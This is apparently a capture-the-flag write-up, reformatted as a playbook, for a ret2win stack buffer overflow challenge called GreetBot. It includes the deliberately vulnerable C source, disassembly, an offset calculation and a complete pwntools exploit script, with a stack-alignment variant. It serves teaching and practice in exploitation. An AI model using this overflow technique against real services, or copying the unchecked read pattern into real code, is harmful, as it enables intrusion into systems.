# GreetBot

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-83C7C67EB6FF26EC`
> Repository: turan-sec/cyberhackconf-2026-writeups
> Original path: pwn/greetbot/README.md
> Source: https://github.com/turan-sec/cyberhackconf-2026-writeups/blob/dfe53e6f25be99e66c21152e77343fad0cd1f590/pwn/greetbot/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Unknown
**Difficulty:** 

## Description

We found a legacy greeting service still running on a production server. The developers swear it's "just a simple greeter" — no harm possible. nc 4444 Attachments: ret2win (binary), ret2win.c (source)

## Concept

We found a legacy greeting service still running on a production server. The developers swear it's "just a simple greeter" — no harm possible. nc 4444 Attachments: ret2win (binary), ret2win.c (source)

## Objective

Reproduce the documented solution for GreetBot and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Checksec / file
- Read the source (provided)
- Find win() address
- Disassemble vuln()

## Tools

netcat, python, pwntools, gdb, checksec, objdump, file

## Phases

### analysis: Checksec / file

No canary → we can overflow freely. No PIE → all addresses are fixed — no leak needed.

```bash
file ret2win
ret2win: ELF 64-bit LSB executable, x86-64 ... not stripped

checksec --file=ret2win
Canary: No   PIE: No   NX: Yes   RELRO: Partial
```

### exploitation: Read the source (provided)

read(0, buf, 256) writes up to 256 bytes into a 64-byte stack buffer. This is a classic stack buffer overflow.

```c
void win() {
    int fd = open("flag.txt", O_RDONLY);
    // ... reads and prints flag, then exit(0)
}

void vuln() {
    char buf[64];
    write(1, "Enter your name: ", 17);
    read(0, buf, 256);        // ← reads 256 bytes into 64-byte buffer!
    write(1, "Hello, ", 7);
    write(1, buf, strlen(buf));
}
```

### analysis: Find win() address

win() is at 0x401186 — fixed because there's no PIE.

**Expected:** $ nm ret2win | grep win
0000000000401186 T win

### analysis: Disassemble vuln()

Stack layout in vuln(): Offset = 64 (buf) + 8 (saved RBP) = 72 bytes

```bash
objdump -d ret2win | grep -A 10 ''
0000000000401263 :
  401263:  push   %rbp
  401264:  mov    %rsp,%rbp
  401267:  sub    $0x40,%rsp     ← allocates 64 bytes (0x40) for buf
  ...
  40126b:  lea    -0x40(%rbp),%rax  ← buf at RBP - 0x40
  ...
  read(0, buf, 256)
```

### analysis: Disassemble vuln() (command 2)

Stack layout in vuln(): Offset = 64 (buf) + 8 (saved RBP) = 72 bytes

Documented artifact:
┌─────────────────────┐  ← RBP - 0x40  (low address)
│  buf[64]            │
├─────────────────────┤  ← RBP
│  saved RBP          │  (8 bytes)
├─────────────────────┤  ← RBP + 0x08  ← we overwrite this
│  saved RIP          │
└─────────────────────┘

### exploitation: Step 3 — Build the Exploit

Payload diagram:

```python
from pwn import *

context.binary = elf = ELF('./ret2win', checksec=False)

WIN    = elf.symbols['win']   # 0x401186
OFFSET = 72                   # 64 buf + 8 saved RBP

p = remote('HOST', 4444)
# p = process('./ret2win')

payload  = b'A' * OFFSET
payload += p64(WIN)

p.recvuntil(b'Enter your name: ')
p.send(payload)
print(p.recvall(timeout=3).decode())
```

**Expected:** [ AAAA...AAAA ][ p64(0x401186) ]
  ← 72 bytes →    win() addr

### analysis: Stack Alignment Note (Educational)

On x86-64, the ABI requires RSP to be 16-byte aligned before call instructions. When overflowing the return address, RSP at win() entry is 16-byte aligned, so calls inside win() work correctly. If you encounter a SIGSEGV inside a libc function (movaps crash in malloc/fopen etc.), prepend a bare ret gadget to realign the stack: This win() uses open()/read() syscall wrappers instead of fopen()/fgets() to avoid glibc malloc alignment requirements entirely.

```python
RET    = 0x401016              # `ret` gadget
payload = b'A' * OFFSET + p64(RET) + p64(WIN)
```

**Expected:** return address, RSP at win() entry is 16-byte aligned, so calls inside win() work correctly.

## Source

- Repository: `turan-sec/cyberhackconf-2026-writeups`
- Path: `pwn/greetbot/README.md`
- Commit: `dfe53e6f25be99e66c21152e77343fad0cd1f590`
- URL: https://github.com/turan-sec/cyberhackconf-2026-writeups/blob/dfe53e6f25be99e66c21152e77343fad0cd1f590/pwn/greetbot/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
